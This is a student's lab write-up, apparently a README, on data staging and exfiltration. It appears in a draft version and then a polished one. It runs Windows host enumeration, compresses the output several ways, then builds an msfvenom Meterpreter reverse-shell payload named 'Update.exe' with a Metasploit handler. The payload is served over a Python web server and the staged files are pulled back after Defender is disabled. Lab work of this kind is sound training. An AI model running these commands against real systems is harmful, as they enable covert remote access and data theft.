## prerequisites 
1. install 7zip from the website 
2. check to make sure the other compression tools are installed doing as follows:
tar --version
makecab /?
diantz /?
Get-Command Compress-Archive

## task 1

I used the following script written in a .ps1 file to complete the first section:
New-Item -ItemType Directory -Path C:\temp -Force

whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1

tasklist > C:\temp\02_running_processes.txt 2>&1

netstat -ano > C:\temp\03_network_connections.txt 2>&1

sc.exe query > C:\temp\04_running_services.txt 2>&1

net.exe user > C:\temp\05_local_users.txt 2>&1

net.exe localgroup > C:\temp\06_local_groups.txt 2>&1

net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1

ipconfig /all > C:\temp\08_network_configuration.txt 2>&1

netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1

arp -a > C:\temp\10_arp_table.txt 2>&1

net.exe session > C:\temp\11_smb_sessions.txt 2>&1

systeminfo > C:\temp\12_system_information.txt 2>&1 

2. five other usable LOLBins
(format later from docs)

3. create a dir for your archived files 
`New-Item -ItemType Directory -Path C:\archives -Force`

then archive them to the new folder

Compress-Archive -Path C:\temp\*.txt ` 

-DestinationPath C:\archives\enumeration-powershell.zip ` 

-Force

<img width="391" height="49" alt="image" src="https://github.com/user-attachments/assets/207f849d-c9c0-4d36-96cb-a1b75a316032" />


use ` Get-Item C:\archives\enumeration-powershell.zip ` to show the zipped files it should look something like the following 
<img width="372" height="110" alt="image" src="https://github.com/user-attachments/assets/85c3d643-a81d-4efe-8c13-9bfd6c2bdec3" />


to use tar run 
` tar -czf C:\archives\enumeration-tar.tar.gz -C C:\temp . `

to verify run

` Get-Item C:\archives\enumeration-tar.tar.gz `

<img width="436" height="124" alt="image" src="https://github.com/user-attachments/assets/6fdbca78-7234-4872-b3b7-7bf8aa844ee8" />


for 7zip run

`& "C:\Tools\7zip\7zr.exe" a C:\archives\enumeration-7zip.7z C:\temp\*.txt`

<img width="407" height="155" alt="image" src="https://github.com/user-attachments/assets/8e9abcc1-21dd-48c5-8545-450c92daaa73" />

i setup a .ps1 file with the following run command for makecab which can be seen bellow


`$ddf = @(`
    `'.OPTION EXPLICIT'`
    `'.Set CabinetNameTemplate=enumeration-makecab.cab'`
    `'.Set DiskDirectoryTemplate=C:\archives'`
    `'.Set CompressionType=MSZIP'`
    `'.Set Cabinet=on'`
    `'.Set Compress=on'`
`)`

`$ddf += Get-ChildItem C:\temp\*.txt | ForEach-Object { $_.FullName }`

`$ddf | Set-Content C:\archives\makecab.ddf`

`makecab /F C:\archives\makecab.ddf`


then verified using: ` Get-Item C:\archives\enumeration-makecab.cab `

<img width="368" height="161" alt="image" src="https://github.com/user-attachments/assets/8aa8409c-a2fb-4324-b21c-33fd5bf85072" />


once youve finished the enumeration you can check your archives using: ` Get-ChildItem C:\archives `

it should look something like this

<img width="404" height="138" alt="image" src="https://github.com/user-attachments/assets/9dc7daf3-a554-4b03-b72c-4af3e86627d7" />

## Task 2

1. create a payload on your kali vm
`msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<Your_Kali_IP> LPORT=4444 -f exe > Update.exe `

2. open `msfconsole`

3. start the handler 

` msf6 > use exploit/multi/handler `

match the payload

` msf6 exploit(multi/handler) > set payload windows/x64/meterpreter/reverse_tcp `

then bind it to your kali

`msf6 exploit(multi/handler) > set LHOST <Your_Kali_IP>
msf6 exploit(multi/handler) > set LPORT 4444
`

and run it

then start a python webserver on your kali in order to download the payload and access it on your windows vm

`python3 -m http.server 80
`

<img width="576" height="442" alt="image" src="https://github.com/user-attachments/assets/e107ccd4-88f3-4de2-8366-da7669955a5c" />

after disabling real time security you can run your payload and connect

<img width="419" height="70" alt="image" src="https://github.com/user-attachments/assets/c98c1d12-5ee8-4ceb-a371-e96656e1b79b" />


then run:
`download c:\temp`

<img width="656" height="608" alt="image" src="https://github.com/user-attachments/assets/3371a5a3-115a-4531-bfb3-b4a93a539121" />


<img width="949" height="219" alt="image" src="https://github.com/user-attachments/assets/0b271a1d-41b7-4624-8475-f6abae661169" />





# Data Staging and Exfiltration

## Prerequisites

1. Install **7-Zip**.
2. Verify the other compression tools are available:

```powershell
tar --version
makecab /?
diantz /?
Get-Command Compress-Archive
```

---

# Task 1: Enumeration and Compression

## System Enumeration

I created `C:\temp` and used a PowerShell script to collect system information into individual text files.

```powershell
New-Item -ItemType Directory -Path C:\temp -Force

whoami /all > C:\temp\01_user_groups_privileges.txt 2>&1
tasklist > C:\temp\02_running_processes.txt 2>&1
netstat -ano > C:\temp\03_network_connections.txt 2>&1
sc.exe query > C:\temp\04_running_services.txt 2>&1
net.exe user > C:\temp\05_local_users.txt 2>&1
net.exe localgroup > C:\temp\06_local_groups.txt 2>&1
net.exe localgroup Administrators > C:\temp\07_administrators.txt 2>&1
ipconfig /all > C:\temp\08_network_configuration.txt 2>&1
netsh advfirewall show allprofiles > C:\temp\09_firewall_policies.txt 2>&1
arp -a > C:\temp\10_arp_table.txt 2>&1
net.exe session > C:\temp\11_smb_sessions.txt 2>&1
systeminfo > C:\temp\12_system_information.txt 2>&1
```

**Screenshot:**  
[INSERT ENUMERATION SCRIPT/OUTPUT SCREENSHOT HERE]

---

## Additional LOLBins

Five additional usable LOLBins were also identified and tested.

**Screenshot:**  
[INSERT LOLBIN SCREENSHOT HERE]

---

## Archive Directory

I created a directory to store the compressed enumeration files.

```powershell
New-Item -ItemType Directory -Path C:\archives -Force
```

---

## PowerShell ZIP

The enumeration files were compressed using PowerShell's `Compress-Archive`.

```powershell
Compress-Archive -Path C:\temp\*.txt `
-DestinationPath C:\archives\enumeration-powershell.zip `
-Force
```

The archive was verified with:

```powershell
Get-Item C:\archives\enumeration-powershell.zip
```

**Screenshot:**  
[INSERT POWERSHELL ZIP SCREENSHOT HERE]

**Verification Screenshot:**  
[INSERT POWERSHELL ZIP VERIFICATION SCREENSHOT HERE]

---

## TAR.GZ

The enumeration files were compressed into a `.tar.gz` archive.

```powershell
tar -czf C:\archives\enumeration-tar.tar.gz -C C:\temp .
```

The archive was verified with:

```powershell
Get-Item C:\archives\enumeration-tar.tar.gz
```

**Screenshot:**  
[INSERT TAR.GZ VERIFICATION SCREENSHOT HERE]

---

## 7-Zip

The files were compressed using 7-Zip.

```powershell
& "C:\Tools\7zip\7zr.exe" a C:\archives\enumeration-7zip.7z C:\temp\*.txt
```

**Screenshot:**  
[INSERT 7-ZIP SCREENSHOT HERE]

---

## MakeCab

I created a PowerShell script that generated a `.ddf` file for `makecab`.

```powershell
$ddf = @(
'.OPTION EXPLICIT'
'.Set CabinetNameTemplate=enumeration-makecab.cab'
'.Set DiskDirectoryTemplate=C:\archives'
'.Set CompressionType=MSZIP'
'.Set Cabinet=on'
'.Set Compress=on'
)

$ddf += Get-ChildItem C:\temp\*.txt | ForEach-Object { $_.FullName }

$ddf | Set-Content C:\archives\makecab.ddf

makecab /F C:\archives\makecab.ddf
```

The archive was verified using:

```powershell
Get-Item C:\archives\enumeration-makecab.cab
```

**Screenshot:**  
[INSERT MAKECAB SCREENSHOT HERE]

---

## Final Archive Verification

After creating the archives, I displayed everything inside `C:\archives`.

```powershell
Get-ChildItem C:\archives
```

**Screenshot:**  
[INSERT FINAL ARCHIVE DIRECTORY SCREENSHOT HERE]

---

# Task 2: File Transfer and Meterpreter

## Payload Creation

On the Kali VM, I created the Windows payload.

```bash
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f exe > Update.exe
```

---

## Metasploit Handler

I launched Metasploit.

```bash
msfconsole
```

Then configured the multi-handler.

```text
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST <KALI_IP>
set LPORT 4444
run
```

---

## Python Web Server

I started a Python web server on Kali so the file could be accessed from the Windows VM.

```bash
python3 -m http.server 80
```

**Screenshot:**  
[INSERT PYTHON WEB SERVER SCREENSHOT HERE]

---

## Meterpreter Connection

After completing the required lab security configuration, the payload was executed and a Meterpreter session connected back to Kali.

**Screenshot:**  
[INSERT METERPRETER CONNECTION SCREENSHOT HERE]

---

## Download Enumeration Files

From the Meterpreter session, I downloaded the enumeration directory.

```text
download c:\temp
```

**Screenshots:**  
[INSERT DOWNLOAD SCREENSHOT 1 HERE]

[INSERT DOWNLOAD SCREENSHOT 2 HERE]

---


# Task 3: Archive Decompression and Verification

## 7-Zip Archive

Created an extraction directory and decompressed the `.7z` archive.

```bash
mkdir extract-7zip
7z x enumeration-7zip.7z -oextract-7zip
ls -lah extract-7zip
```

---

## ZIP Archive

Created an extraction directory and decompressed the `.zip` archive.

```bash
mkdir extract-zip
unzip enumeration-powershell.zip -d extract-zip
ls -lah extract-zip
```

---

## TAR.GZ Archive

Created an extraction directory and decompressed the `.tar.gz` archive.

```bash
mkdir extract-tar
tar -xvzf enumeration-tar.tar.gz -C extract-tar
ls -lah extract-tar
```

---

## File Verification

The extracted files were listed and one file from each archive was opened to verify that it was readable and matched the original data.

```bash
find extract-7zip -type f
find extract-zip -type f
find extract-tar -type f
```

Videos:


https://github.com/user-attachments/assets/3b056268-0603-4f2b-9913-795919d9b9a0



https://github.com/user-attachments/assets/12707577-4ce7-40b1-8f95-13021068cd9c


## Questions

**Which archive format produced the smallest file?**  
The 7-Zip archive was the smallest at approximately **7.1 KB**.

**Which compression tool was easiest to use?**  
ZIP was the easiest because the `zip` and `unzip` commands were simple and straightforward it also required no setup on the Windows box to use.



